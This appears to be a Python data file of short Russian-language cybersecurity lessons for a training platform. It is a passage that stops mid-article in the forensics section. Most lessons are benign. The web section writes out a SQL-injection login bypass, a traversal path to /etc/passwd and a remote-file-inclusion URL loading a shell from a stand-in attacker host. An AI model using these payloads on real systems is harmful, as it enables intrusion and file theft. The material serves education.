#!/usr/bin/env python3
"""
Данные для раздела обучения CyberLab
Автор: Oncilla (https://github.com/Oncillaa)
"""

LEARNING_CATEGORIES = [
    {
        "id": "basics",
        "title": "🔰 Основы кибербезопасности",
        "description": "CIA Triad, типы хакеров, атаки, защита, порты",
        "icon": "🔰",
        "article_count": 10
    },
    {
        "id": "crypto",
        "title": "🔐 Криптография",
        "description": "Base64, ROT13, Hex, MD5, SHA, AES, RSA, XOR, Morse",
        "icon": "🔐",
        "article_count": 10
    },
    {
        "id": "web",
        "title": "🌐 Веб-уязвимости",
        "description": "SQLi, XSS, CSRF, LFI/RFI, File Upload, HTTP коды",
        "icon": "🌐",
        "article_count": 10
    },
    {
        "id": "network",
        "title": "📡 Сетевые технологии",
        "description": "TCP/IP, DNS, порты, протоколы, Nmap, Wireshark",
        "icon": "📡",
        "article_count": 10
    },
    {
        "id": "linux",
        "title": "🐧 Linux для хакеров",
        "description": "Команды, права, bash, автоматизация, сеть",
        "icon": "🐧",
        "article_count": 10
    },
    {
        "id": "steganography",
        "title": "🖼 Стеганография",
        "description": "LSB, steghide, zsteg, аудио, форматы файлов",
        "icon": "🖼",
        "article_count": 8
    },
    {
        "id": "reverse",
        "title": "🔧 Reverse Engineering",
        "description": "Ghidra, IDA, ассемблер, регистры, уязвимости",
        "icon": "🔧",
        "article_count": 8
    },
    {
        "id": "osint",
        "title": "🔍 OSINT",
        "description": "Google Dorks, Shodan, ExifTool, WHOIS, соцсети",
        "icon": "🔍",
        "article_count": 8
    },
    {
        "id": "forensics",
        "title": "🔬 Форензика",
        "description": "Сигнатуры, file carving, память, диски, инструменты",
        "icon": "🔬",
        "article_count": 8
    }
]

ARTICLES = {
    # ==================== ОСНОВЫ (10 статей) ====================
    "basics_cia_triad": {
        "id": "basics_cia_triad",
        "category": "basics",
        "title": "CIA Triad — три кита безопасности",
        "short_description": "Конфиденциальность, целостность, доступность",
        "reading_time": 8,
        "difficulty": "Легко",
        "content": """
# CIA Triad — три кита безопасности

CIA Triad — три главных принципа информационной безопасности.

| Принцип | Простыми словами |
|---------|-----------------|
| Конфиденциальность | Твой секрет знаешь только ты |
| Целостность | Твои данные никто не подменил |
| Доступность | Твои данные всегда под рукой |

## Конфиденциальность

Защита данных от несанкционированного доступа.

**Методы:** шифрование (AES, RSA), двухфакторная аутентификация, права доступа.

## Целостность

Гарантия, что данные не изменены.

**Методы:** хеш-суммы (MD5, SHA-256), цифровые подписи, контроль версий.

## Доступность

Данные доступны, когда нужны.

**Методы:** резервные копии, балансировка нагрузки, защита от DDoS.

## Практика

Зайди в комнату «Основы кибербезопасности» — 40 заданий!
"""
    },
    "basics_hackers": {
        "id": "basics_hackers",
        "category": "basics",
        "title": "Типы хакеров",
        "short_description": "White Hat, Black Hat, Grey Hat",
        "reading_time": 7,
        "difficulty": "Легко",
        "content": """
# Типы хакеров

| Тип | Легальность | Кто это |
|-----|-------------|---------|
| White Hat | Законно | Пентестеры, баг-баунти |
| Black Hat | Незаконно | Взломщики |
| Grey Hat | Спорно | На грани |

## White Hat

Работают с разрешения. Ищут уязвимости за деньги.

## Black Hat

Взламывают незаконно. Наказание в РФ — до 10 лет.

## Grey Hat

Взламывают «ради интереса», сообщают владельцу.

## Практика

Зайди в комнату «Основы кибербезопасности».
"""
    },
    "basics_osi": {
        "id": "basics_osi",
        "category": "basics",
        "title": "Модель OSI",
        "short_description": "7 уровней сетевой модели",
        "reading_time": 8,
        "difficulty": "Средне",
        "content": """
# Модель OSI — 7 уровней

| # | Уровень | Протоколы |
|---|---------|-----------|
| 7 | Прикладной | HTTP, DNS |
| 6 | Представления | SSL, TLS |
| 5 | Сеансовый | NetBIOS |
| 4 | Транспортный | TCP, UDP |
| 3 | Сетевой | IP, ICMP |
| 2 | Канальный | Ethernet |
| 1 | Физический | USB |

## Практика

Пройди комнату «Сетевые технологии».
"""
    },
    "basics_ports": {
        "id": "basics_ports",
        "category": "basics",
        "title": "Порты, которые должен знать каждый",
        "short_description": "Основные порты",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# Порты

| Порт | Протокол | Назначение |
|------|----------|------------|
| 22 | SSH | Удалённый доступ |
| 80 | HTTP | Веб |
| 443 | HTTPS | Веб с шифрованием |
| 3306 | MySQL | База данных |

## Проверка порта

**Linux:**

    nc -zv localhost 22

**Windows:**

    Test-NetConnection localhost -Port 22

## Практика

Пройди комнату «Сетевые технологии».
"""
    },
    "basics_phishing": {
        "id": "basics_phishing",
        "category": "basics",
        "title": "Фишинг — как распознать",
        "short_description": "Поддельные письма и сайты",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# Фишинг

Атака, когда злоумышленник выдаёт себя за доверенную организацию.

## Признаки

- Подозрительный адрес
- Ошибки в тексте
- Срочные требования
- Поддельные ссылки

## Практика

Зайди в комнату «Основы кибербезопасности».
"""
    },
    "basics_ransomware": {
        "id": "basics_ransomware",
        "category": "basics",
        "title": "Ransomware",
        "short_description": "Вирусы-вымогатели",
        "reading_time": 7,
        "difficulty": "Средне",
        "content": """
# Ransomware

Вредоносное ПО, шифрующее файлы за выкуп.

## Примеры

- WannaCry (2017)
- NotPetya (2017)
- LockBit (2022-2024)

## Практика

Зайди в комнату «Основы кибербезопасности».
"""
    },
    "basics_social_engineering": {
        "id": "basics_social_engineering",
        "category": "basics",
        "title": "Социальная инженерия",
        "short_description": "Атаки через психологию",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# Социальная инженерия

Атаки через психологию.

## Методы

- Pretexting — выдуманная история
- Baiting — заражённая флешка
- Tailgating — проход за сотрудником

## Практика

Зайди в комнату «Основы кибербезопасности».
"""
    },
    "basics_ddos": {
        "id": "basics_ddos",
        "category": "basics",
        "title": "DDoS-атаки",
        "short_description": "Отказ в обслуживании",
        "reading_time": 7,
        "difficulty": "Средне",
        "content": """
# DDoS

Заваливание сервера запросами.

## Защита

Cloudflare, rate limiting, балансировка.

## Практика

Зайди в комнату «Основы кибербезопасности».
"""
    },
    "basics_vpn": {
        "id": "basics_vpn",
        "category": "basics",
        "title": "VPN и прокси",
        "short_description": "Анонимность в сети",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# VPN и прокси

## VPN

Шифрует весь трафик через туннель.

## Прокси

Посредник между тобой и интернетом.

## Практика

Зайди в комнату «Основы кибербезопасности».
"""
    },
    "basics_passwords": {
        "id": "basics_passwords",
        "category": "basics",
        "title": "Безопасные пароли",
        "short_description": "Как создавать и хранить пароли",
        "reading_time": 7,
        "difficulty": "Легко",
        "content": """
# Безопасные пароли

## Правила

- Минимум 12 символов
- Буквы, цифры, спецсимволы
- Не использовать словарные слова
- Уникальный для каждого сайта

## Менеджеры паролей

Bitwarden, KeePass, 1Password.

## Практика

Зайди в комнату «Основы кибербезопасности».
"""
    },

    # ==================== КРИПТОГРАФИЯ (10 статей) ====================
    "crypto_base64": {
        "id": "crypto_base64",
        "category": "crypto",
        "title": "Base64 — полный гайд",
        "short_description": "Кодирование и декодирование",
        "reading_time": 12,
        "difficulty": "Легко",
        "content": """
# Base64 — полный гайд

## КОДИРОВАНИЕ

**Linux:**

    echo -n "Hello" | base64

**Windows PowerShell:**

    [Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes("Hello"))

**Python:**

    import base64
    encoded = base64.b64encode(b"Hello").decode()

## ДЕКОДИРОВАНИЕ

**Linux:**

    echo "SGVsbG8=" | base64 -d

**Windows PowerShell:**

    [System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("SGVsbG8="))

**Python:**

    import base64
    decoded = base64.b64decode("SGVsbG8=").decode()

## Практика

Расшифруй: Q3liZXJMYWIgSXMgQXdlc29tZSE=
"""
    },
    "crypto_rot13": {
        "id": "crypto_rot13",
        "category": "crypto",
        "title": "ROT13",
        "short_description": "Шифр сдвига на 13",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# ROT13

**Linux:**

    echo "Hello" | tr 'A-Za-z' 'N-ZA-Mn-za-m'

**Python:**

    import codecs
    codecs.encode("Hello", "rot_13")

## Практика

Расшифруй: PloreYnO vf pbby!
"""
    },
    "crypto_hex": {
        "id": "crypto_hex",
        "category": "crypto",
        "title": "Hex",
        "short_description": "Шестнадцатеричное кодирование",
        "reading_time": 8,
        "difficulty": "Легко",
        "content": """
# Hex

**Linux кодирование:**

    echo -n "Hello" | xxd -p

**Linux декодирование:**

    echo "48656c6c6f" | xxd -r -p

**Python:**

    "Hello".encode().hex()
    bytes.fromhex("48656c6c6f").decode()

## Практика

Расшифруй: 666c61677b6865785f69735f66756e7d
"""
    },
    "crypto_hash": {
        "id": "crypto_hash",
        "category": "crypto",
        "title": "Хеширование",
        "short_description": "MD5, SHA-1, SHA-256",
        "reading_time": 10,
        "difficulty": "Средне",
        "content": """
# Хеширование

| Алгоритм | Безопасность |
|----------|-------------|
| MD5 | Взломан |
| SHA-1 | Взломан |
| SHA-256 | Безопасен |

**Linux:**

    echo -n "password" | md5sum
    echo -n "password" | sha256sum

**Python:**

    import hashlib
    hashlib.md5(b"password").hexdigest()

## Практика

Найди исходник для MD5: 5f4dcc3b5aa765d61d8327deb882cf99
"""
    },
    "crypto_caesar": {
        "id": "crypto_caesar",
        "category": "crypto",
        "title": "Шифр Цезаря",
        "short_description": "Шифр сдвига",
        "reading_time": 10,
        "difficulty": "Легко",
        "content": """
# Шифр Цезаря

**Linux:**

    echo "HELLO" | tr 'A-Za-z' 'D-ZA-Cd-za-c'

**Python:**

    def caesar(text, shift):
        result = ""
        for char in text:
            if char.isalpha():
                base = ord('A') if char.isupper() else ord('a')
                result += chr((ord(char) - base + shift) % 26 + base)
            else:
                result += char
        return result

## Практика

Расшифруй: iodj{fdhvdu_lv_hdvb} (сдвиг 3)
"""
    },
    "crypto_aes_rsa": {
        "id": "crypto_aes_rsa",
        "category": "crypto",
        "title": "AES и RSA",
        "short_description": "Современное шифрование",
        "reading_time": 12,
        "difficulty": "Сложно",
        "content": """
# AES и RSA

## AES

Симметричное шифрование. Один ключ.

## RSA

Асимметричное. Пара ключей.

## Практика

Пройди комнату «Криптография».
"""
    },
    "crypto_base32": {
        "id": "crypto_base32",
        "category": "crypto",
        "title": "Base32",
        "short_description": "Кодирование Base32",
        "reading_time": 6,
        "difficulty": "Средне",
        "content": """
# Base32

**Linux:**

    echo -n "Hello" | base32

**Python:**

    import base64
    base64.b32encode(b"Hello")

## Практика

Расшифруй: JBSWY3DPEBLW64TMMQQQ====
"""
    },
    "crypto_xor": {
        "id": "crypto_xor",
        "category": "crypto",
        "title": "XOR шифрование",
        "short_description": "Исключающее ИЛИ",
        "reading_time": 8,
        "difficulty": "Средне",
        "content": """
# XOR шифрование

    A XOR B = C
    C XOR B = A

**Python:**

    def xor(text, key):
        return ''.join(chr(ord(c) ^ ord(key[i % len(key)])) for i, c in enumerate(text))

## Практика

Расшифруй XOR с ключом 'key': 0400001d1a1c
"""
    },
    "crypto_morse": {
        "id": "crypto_morse",
        "category": "crypto",
        "title": "Азбука Морзе",
        "short_description": "Классический код",
        "reading_time": 5,
        "difficulty": "Легко",
        "content": """
# Азбука Морзе

    SOS → ... --- ...
    HELLO → .... . .-.. .-.. ---

## Практика

Расшифруй: ..-. .-.. .- --. -.--. -- --- .-. ... . -.--.-
"""
    },
    "crypto_combined": {
        "id": "crypto_combined",
        "category": "crypto",
        "title": "Комбинированные шифры",
        "short_description": "Многослойное кодирование",
        "reading_time": 10,
        "difficulty": "Сложно",
        "content": """
# Комбинированные шифры

Часто флаги кодируют несколько раз.

## Пример

Base64 → ROT13 → Hex

**Решение:**

1. Сначала Hex → текст
2. Потом ROT13
3. Потом Base64

## Практика

Расшифруй: Сначала ROT13, потом Base64: U3ludCB2ZiBncnJldA==
"""
    },

    # ==================== ВЕБ (10 статей) ====================
    "web_sqli": {
        "id": "web_sqli",
        "category": "web",
        "title": "SQL Injection",
        "short_description": "Основы SQL-инъекций",
        "reading_time": 12,
        "difficulty": "Средне",
        "content": """
# SQL Injection

Внедрение SQL-кода в запрос.

## Пример

    SELECT * FROM users WHERE id = 1 OR 1=1

## Обход авторизации

    ' OR '1'='1' --

## Практика

DVWA → SQL Injection
"""
    },
    "web_xss": {
        "id": "web_xss",
        "category": "web",
        "title": "XSS",
        "short_description": "Межсайтовый скриптинг",
        "reading_time": 8,
        "difficulty": "Средне",
        "content": """
# XSS

| Тип | Описание |
|-----|----------|
| Reflected | Сразу |
| Stored | Сохраняется |
| DOM-based | В JavaScript |

## Практика

DVWA → XSS (Reflected)
"""
    },
    "web_csrf": {
        "id": "web_csrf",
        "category": "web",
        "title": "CSRF",
        "short_description": "Подделка запросов",
        "reading_time": 6,
        "difficulty": "Средне",
        "content": """
# CSRF

Заставляет пользователя выполнить нежелательное действие.

## Практика

DVWA → CSRF
"""
    },
    "web_file_upload": {
        "id": "web_file_upload",
        "category": "web",
        "title": "Загрузка файлов",
        "short_description": "Опасная уязвимость",
        "reading_time": 7,
        "difficulty": "Средне",
        "content": """
# Загрузка файлов

Можно загрузить PHP-shell.

## Практика

DVWA → File Upload
"""
    },
    "web_directory_traversal": {
        "id": "web_directory_traversal",
        "category": "web",
        "title": "Directory Traversal",
        "short_description": "Чтение файлов",
        "reading_time": 7,
        "difficulty": "Средне",
        "content": """
# Directory Traversal

    ../../../../etc/passwd

## Практика

DVWA → File Inclusion
"""
    },
    "web_lfi_rfi": {
        "id": "web_lfi_rfi",
        "category": "web",
        "title": "LFI и RFI",
        "short_description": "Включение файлов",
        "reading_time": 8,
        "difficulty": "Сложно",
        "content": """
# LFI и RFI

**LFI:** ?page=../../etc/passwd

**RFI:** ?page=http://evil.com/shell.txt

## Практика

DVWA → File Inclusion
"""
    },
    "web_http_codes": {
        "id": "web_http_codes",
        "category": "web",
        "title": "HTTP коды ответов",
        "short_description": "Все основные коды",
        "reading_time": 8,
        "difficulty": "Легко",
        "content": """
# HTTP коды

| Код | Значение |
|-----|----------|
| 200 | OK |
| 301 | Moved Permanently |
| 403 | Forbidden |
| 404 | Not Found |
| 500 | Internal Server Error |
| 503 | Service Unavailable |

## Практика

Зайди в комнату «Веб-уязвимости».
"""
    },
    "web_cookies": {
        "id": "web_cookies",
        "category": "web",
        "title": "Cookies и сессии",
        "short_description": "Хранение состояния",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# Cookies

Маленькие файлы для хранения сессии.

## Флаги

- HttpOnly — защита от XSS
- Secure — только HTTPS
- SameSite — защита от CSRF

## Практика

Зайди в комнату «Веб-уязвимости».
"""
    },
    "web_csp": {
        "id": "web_csp",
        "category": "web",
        "title": "Content Security Policy",
        "short_description": "Защита от XSS",
        "reading_time": 6,
        "difficulty": "Средне",
        "content": """
# CSP

Заголовок, ограничивающий источники скриптов.

## Практика

Зайди в комнату «Веб-уязвимости».
"""
    },
    "web_https": {
        "id": "web_https",
        "category": "web",
        "title": "HTTPS и SSL/TLS",
        "short_description": "Шифрование трафика",
        "reading_time": 7,
        "difficulty": "Средне",
        "content": """
# HTTPS и SSL/TLS

HTTPS = HTTP + шифрование (TLS).

## Практика

Зайди в комнату «Веб-уязвимости».
"""
    },

    # ==================== СЕТИ (10 статей) ====================
    "network_osi": {
        "id": "network_osi",
        "category": "network",
        "title": "Модель OSI",
        "short_description": "7 уровней",
        "reading_time": 8,
        "difficulty": "Средне",
        "content": """
# Модель OSI

| # | Уровень | Протоколы |
|---|---------|-----------|
| 7 | Прикладной | HTTP, DNS |
| 4 | Транспортный | TCP, UDP |
| 3 | Сетевой | IP, ICMP |

## Практика

Пройди комнату «Сетевые технологии».
"""
    },
    "network_dns": {
        "id": "network_dns",
        "category": "network",
        "title": "DNS",
        "short_description": "Система доменных имён",
        "reading_time": 6,
        "difficulty": "Средне",
        "content": """
# DNS

**Linux:** nslookup google.com

**Windows:** Resolve-DnsName google.com

## Практика

Пройди комнату «Сетевые технологии».
"""
    },
    "network_tcp_udp": {
        "id": "network_tcp_udp",
        "category": "network",
        "title": "TCP vs UDP",
        "short_description": "Разница протоколов",
        "reading_time": 5,
        "difficulty": "Легко",
        "content": """
# TCP vs UDP

| Свойство | TCP | UDP |
|----------|-----|-----|
| Надёжность | Да | Нет |
| Скорость | Медленнее | Быстрее |

## Практика

Пройди комнату «Сетевые технологии».
"""
    },
    "network_ports": {
        "id": "network_ports",
        "category": "network",
        "title": "Порты",
        "short_description": "Основные порты",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# Порты

| Порт | Протокол |
|------|----------|
| 22 | SSH |
| 80 | HTTP |
| 443 | HTTPS |
| 3306 | MySQL |

## Практика

Пройди комнату «Сетевые технологии».
"""
    },
    "network_nmap": {
        "id": "network_nmap",
        "category": "network",
        "title": "Nmap",
        "short_description": "Сканер портов",
        "reading_time": 12,
        "difficulty": "Средне",
        "content": """
# Nmap

    nmap -sV target
    nmap -sS target
    nmap -A target

## Практика

Просканируй DVWA.
"""
    },
    "network_wireshark": {
        "id": "network_wireshark",
        "category": "network",
        "title": "Wireshark",
        "short_description": "Анализ трафика",
        "reading_time": 10,
        "difficulty": "Средне",
        "content": """
# Wireshark

Инструмент для анализа сетевого трафика.

## Фильтры

    http
    tcp.port == 80
    dns

## Практика

Проанализируй трафик.
"""
    },
    "network_ip": {
        "id": "network_ip",
        "category": "network",
        "title": "IP-адреса",
        "short_description": "IPv4 и IPv6",
        "reading_time": 7,
        "difficulty": "Легко",
        "content": """
# IP-адреса

## IPv4

32 бита, 4 октета: 192.168.1.1

## IPv6

128 бит: 2001:db8::1

## Практика

Пройди комнату «Сетевые технологии».
"""
    },
    "network_subnet": {
        "id": "network_subnet",
        "category": "network",
        "title": "Подсети и маски",
        "short_description": "CIDR, маски",
        "reading_time": 8,
        "difficulty": "Сложно",
        "content": """
# Подсети

| CIDR | Маска |
|------|-------|
| /24 | 255.255.255.0 |
| /16 | 255.255.0.0 |

## Практика

Пройди комнату «Сетевые технологии».
"""
    },
    "network_dhcp": {
        "id": "network_dhcp",
        "category": "network",
        "title": "DHCP",
        "short_description": "Раздача IP-адресов",
        "reading_time": 5,
        "difficulty": "Легко",
        "content": """
# DHCP

Протокол для автоматической раздачи IP-адресов.

## Практика

Пройди комнату «Сетевые технологии».
"""
    },
    "network_arp": {
        "id": "network_arp",
        "category": "network",
        "title": "ARP",
        "short_description": "IP в MAC",
        "reading_time": 5,
        "difficulty": "Средне",
        "content": """
# ARP

Преобразует IP-адреса в MAC-адреса.

## Практика

Пройди комнату «Сетевые технологии».
"""
    },

    # ==================== LINUX (10 статей) ====================
    "linux_commands": {
        "id": "linux_commands",
        "category": "linux",
        "title": "Основные команды",
        "short_description": "Навигация, файлы, права",
        "reading_time": 12,
        "difficulty": "Легко",
        "content": """
# Основные команды Linux

    pwd
    ls -la
    cd /path
    cat file.txt
    grep "text" file
    find / -name "*.txt"
    chmod 777 file
    sudo command

## Практика

Пройди комнату «Linux для хакеров».
"""
    },
    "linux_permissions": {
        "id": "linux_permissions",
        "category": "linux",
        "title": "Права доступа",
        "short_description": "chmod, chown, SUID",
        "reading_time": 8,
        "difficulty": "Средне",
        "content": """
# Права доступа

| Число | Права |
|-------|-------|
| 7 | rwx |
| 6 | rw- |
| 5 | r-x |
| 4 | r-- |

## Практика

Пройди комнату «Linux для хакеров».
"""
    },
    "linux_scripts": {
        "id": "linux_scripts",
        "category": "linux",
        "title": "Bash-скрипты",
        "short_description": "Автоматизация",
        "reading_time": 10,
        "difficulty": "Средне",
        "content": """
# Bash-скрипты

    for i in {1..10}; do echo $i; done
    if [ -f file.txt ]; then echo "exists"; fi

## Практика

Пройди комнату «Linux для хакеров».
"""
    },
    "linux_grep": {
        "id": "linux_grep",
        "category": "linux",
        "title": "Grep",
        "short_description": "Поиск текста",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# Grep

    grep "pattern" file.txt
    grep -r "pattern" /dir/
    grep -i "pattern" file.txt

## Практика

Пройди комнату «Linux для хакеров».
"""
    },
    "linux_find": {
        "id": "linux_find",
        "category": "linux",
        "title": "Find",
        "short_description": "Поиск файлов",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# Find

    find / -name "*.txt"
    find / -type f -mtime -1
    find / -perm -u=s

## Практика

Пройди комнату «Linux для хакеров».
"""
    },
    "linux_network": {
        "id": "linux_network",
        "category": "linux",
        "title": "Сетевые команды",
        "short_description": "netstat, ss, ifconfig",
        "reading_time": 8,
        "difficulty": "Средне",
        "content": """
# Сетевые команды

    netstat -tulpn
    ss -tulpn
    ifconfig
    ip addr

## Практика

Пройди комнату «Linux для хакеров».
"""
    },
    "linux_ssh": {
        "id": "linux_ssh",
        "category": "linux",
        "title": "SSH",
        "short_description": "Удалённый доступ",
        "reading_time": 7,
        "difficulty": "Средне",
        "content": """
# SSH

    ssh user@host
    scp file.txt user@host:/path/

## Практика

Пройди комнату «Linux для хакеров».
"""
    },
    "linux_suid": {
        "id": "linux_suid",
        "category": "linux",
        "title": "SUID и повышение привилегий",
        "short_description": "Поиск SUID",
        "reading_time": 8,
        "difficulty": "Сложно",
        "content": """
# SUID

    find / -perm -u=s -type f 2>/dev/null

## Практика

Пройди комнату «Linux для хакеров».
"""
    },
    "linux_cron": {
        "id": "linux_cron",
        "category": "linux",
        "title": "Cron и автозадачи",
        "short_description": "Планировщик задач",
        "reading_time": 6,
        "difficulty": "Средне",
        "content": """
# Cron

    crontab -e
    * * * * * command

## Практика

Пройди комнату «Linux для хакеров».
"""
    },
    "linux_logs": {
        "id": "linux_logs",
        "category": "linux",
        "title": "Логи",
        "short_description": "Просмотр логов",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# Логи

    tail -f /var/log/syslog
    journalctl -xe

## Практика

Пройди комнату «Linux для хакеров».
"""
    },

    # ==================== СТЕГАНОГРАФИЯ (8 статей) ====================
    "stego_lsb": {
        "id": "stego_lsb",
        "category": "steganography",
        "title": "LSB стеганография",
        "short_description": "Скрытие в изображениях",
        "reading_time": 6,
        "difficulty": "Средне",
        "content": """
# LSB

Скрытие в наименее значимых битах.

    zsteg image.png

## Практика

Скачай CTF-файл.
"""
    },
    "stego_steghide": {
        "id": "stego_steghide",
        "category": "steganography",
        "title": "Steghide",
        "short_description": "Инструмент для JPEG",
        "reading_time": 6,
        "difficulty": "Средне",
        "content": """
# Steghide

    steghide embed -cf image.jpg -ef secret.txt
    steghide extract -sf image.jpg

## Практика

Скачай CTF-файл.
"""
    },
    "stego_zsteg": {
        "id": "stego_zsteg",
        "category": "steganography",
        "title": "Zsteg",
        "short_description": "Инструмент для PNG",
        "reading_time": 5,
        "difficulty": "Средне",
        "content": """
# Zsteg

    zsteg image.png
    zsteg -a image.png

## Практика

Скачай CTF-файл.
"""
    },
    "stego_audio": {
        "id": "stego_audio",
        "category": "steganography",
        "title": "Аудио-стеганография",
        "short_description": "Спектрограмма",
        "reading_time": 5,
        "difficulty": "Средне",
        "content": """
# Аудио-стеганография

Скрытие в спектрограмме.

## Практика

Скачай CTF-файл.
"""
    },
    "stego_metadata": {
        "id": "stego_metadata",
        "category": "steganography",
        "title": "Метаданные",
        "short_description": "Скрытие в EXIF",
        "reading_time": 5,
        "difficulty": "Легко",
        "content": """
# Метаданные

    exiftool image.jpg

## Практика

Скачай CTF-файл.
"""
    },
    "stego_strings": {
        "id": "stego_strings",
        "category": "steganography",
        "title": "Строки в файлах",
        "short_description": "strings для изображений",
        "reading_time": 4,
        "difficulty": "Легко",
        "content": """
# Strings

    strings image.png | grep flag

## Практика

Скачай CTF-файл.
"""
    },
    "stego_formats": {
        "id": "stego_formats",
        "category": "steganography",
        "title": "Форматы файлов",
        "short_description": "JPEG, PNG, GIF, BMP",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# Форматы

| Формат | Особенность |
|--------|-------------|
| JPEG | Сжатие |
| PNG | Без потерь |
| GIF | Анимация |

## Практика

Скачай CTF-файл.
"""
    },
    "stego_combined": {
        "id": "stego_combined",
        "category": "steganography",
        "title": "Комбинированная стеганография",
        "short_description": "Многослойное скрытие",
        "reading_time": 7,
        "difficulty": "Сложно",
        "content": """
# Комбинированная стеганография

1. Проверь метаданные
2. Проверь strings
3. Проверь LSB
4. Проверь steghide

## Практика

Скачай CTF-файл.
"""
    },

    # ==================== REVERSE (8 статей) ====================
    "reverse_ghidra": {
        "id": "reverse_ghidra",
        "category": "reverse",
        "title": "Ghidra",
        "short_description": "Инструмент от NSA",
        "reading_time": 8,
        "difficulty": "Средне",
        "content": """
# Ghidra

Бесплатный фреймворк для RE.

## Практика

Пройди комнату «Reverse Engineering».
"""
    },
    "reverse_strings": {
        "id": "reverse_strings",
        "category": "reverse",
        "title": "Команда strings",
        "short_description": "Строки в бинарнике",
        "reading_time": 4,
        "difficulty": "Легко",
        "content": """
# Strings

    strings binary.bin

## Практика

Скачай CTF-файл.
"""
    },
    "reverse_asm": {
        "id": "reverse_asm",
        "category": "reverse",
        "title": "Ассемблер",
        "short_description": "mov, jmp, cmp, call",
        "reading_time": 10,
        "difficulty": "Сложно",
        "content": """
# Ассемблер

| Команда | Действие |
|---------|----------|
| mov | Переместить |
| jmp | Прыгнуть |
| cmp | Сравнить |
| call | Вызвать |
| push | В стек |
| pop | Из стека |

## Практика

Пройди комнату «Reverse Engineering».
"""
    },
    "reverse_registers": {
        "id": "reverse_registers",
        "category": "reverse",
        "title": "Регистры",
        "short_description": "EAX, EBX, ECX, EDX",
        "reading_time": 6,
        "difficulty": "Сложно",
        "content": """
# Регистры

| Регистр | Назначение |
|---------|------------|
| EAX | Возврат |
| EBX | База |
| ECX | Счётчик |
| EDX | Данные |

## Практика

Пройди комнату «Reverse Engineering».
"""
    },
    "reverse_stack": {
        "id": "reverse_stack",
        "category": "reverse",
        "title": "Стек",
        "short_description": "push и pop",
        "reading_time": 6,
        "difficulty": "Сложно",
        "content": """
# Стек

LIFO — Last In, First Out.

## Практика

Пройди комнату «Reverse Engineering».
"""
    },
    "reverse_overflow": {
        "id": "reverse_overflow",
        "category": "reverse",
        "title": "Переполнение буфера",
        "short_description": "Buffer overflow",
        "reading_time": 10,
        "difficulty": "Сложно",
        "content": """
# Buffer Overflow

Запись данных за границы буфера.

## Практика

Пройди комнату «Reverse Engineering».
"""
    },
    "reverse_ida": {
        "id": "reverse_ida",
        "category": "reverse",
        "title": "IDA Pro",
        "short_description": "Платный инструмент",
        "reading_time": 6,
        "difficulty": "Средне",
        "content": """
# IDA Pro

Платный инструмент для RE.

## Практика

Пройди комнату «Reverse Engineering».
"""
    },
    "reverse_tools": {
        "id": "reverse_tools",
        "category": "reverse",
        "title": "Инструменты для RE",
        "short_description": "Обзор инструментов",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# Инструменты

- Ghidra — бесплатный
- IDA Pro — платный
- radare2 — CLI
- Binary Ninja — платный

## Практика

Пройди комнату «Reverse Engineering».
"""
    },

    # ==================== OSINT (8 статей) ====================
    "osint_google_dorks": {
        "id": "osint_google_dorks",
        "category": "osint",
        "title": "Google Dorks",
        "short_description": "Продвинутый поиск",
        "reading_time": 8,
        "difficulty": "Средне",
        "content": """
# Google Dorks

| Оператор | Пример |
|----------|--------|
| site: | site:github.com "password" |
| filetype: | filetype:pdf "confidential" |
| intitle: | intitle:"index of" |
| inurl: | inurl:admin |

## Практика

Пройди комнату «OSINT».
"""
    },
    "osint_shodan": {
        "id": "osint_shodan",
        "category": "osint",
        "title": "Shodan",
        "short_description": "Поисковик устройств",
        "reading_time": 6,
        "difficulty": "Средне",
        "content": """
# Shodan

    port:22
    country:RU
    product:Apache

## Практика

Пройди комнату «OSINT».
"""
    },
    "osint_exiftool": {
        "id": "osint_exiftool",
        "category": "osint",
        "title": "ExifTool",
        "short_description": "Метаданные",
        "reading_time": 5,
        "difficulty": "Легко",
        "content": """
# ExifTool

    exiftool image.jpg

## Практика

Скачай CTF-файл.
"""
    },
    "osint_whois": {
        "id": "osint_whois",
        "category": "osint",
        "title": "WHOIS",
        "short_description": "Информация о домене",
        "reading_time": 5,
        "difficulty": "Легко",
        "content": """
# WHOIS

    whois google.com

## Практика

Пройди комнату «OSINT».
"""
    },
    "osint_wayback": {
        "id": "osint_wayback",
        "category": "osint",
        "title": "Wayback Machine",
        "short_description": "Архив сайтов",
        "reading_time": 5,
        "difficulty": "Легко",
        "content": """
# Wayback Machine

Архив старых версий сайтов.

## Практика

Пройди комнату «OSINT».
"""
    },
    "osint_social": {
        "id": "osint_social",
        "category": "osint",
        "title": "Социальные сети",
        "short_description": "Поиск людей",
        "reading_time": 6,
        "difficulty": "Средне",
        "content": """
# Социальные сети

Поиск людей в VK, Telegram, Instagram.

## Практика

Пройди комнату «OSINT».
"""
    },
    "osint_hunter": {
        "id": "osint_hunter",
        "category": "osint",
        "title": "Hunter.io",
        "short_description": "Поиск email",
        "reading_time": 5,
        "difficulty": "Легко",
        "content": """
# Hunter.io

Поиск email-адресов по домену.

## Практика

Пройди комнату «OSINT».
"""
    },
    "osint_tools": {
        "id": "osint_tools",
        "category": "osint",
        "title": "Инструменты OSINT",
        "short_description": "Maltego, theHarvester",
        "reading_time": 6,
        "difficulty": "Средне",
        "content": """
# Инструменты OSINT

- Maltego — графы связей
- theHarvester — email и поддомены
- Sublist3r — поддомены

## Практика

Пройди комнату «OSINT».
"""
    },

    # ==================== ФОРЕНЗИКА (8 статей) ====================
    "forensics_signatures": {
        "id": "forensics_signatures",
        "category": "forensics",
        "title": "Сигнатуры файлов",
        "short_description": "Magic bytes",
        "reading_time": 8,
        "difficulty": "Средне",
        "content": """
# Сигнатуры файлов

| Формат | Сигнатура |
|--------|-----------|
| JPEG | FF D8 FF E0 |
| PNG | 89 50 4E 47 |
| PDF | 25 50 44 46 |
| ZIP | 50 4B 03 04 |

## Практика

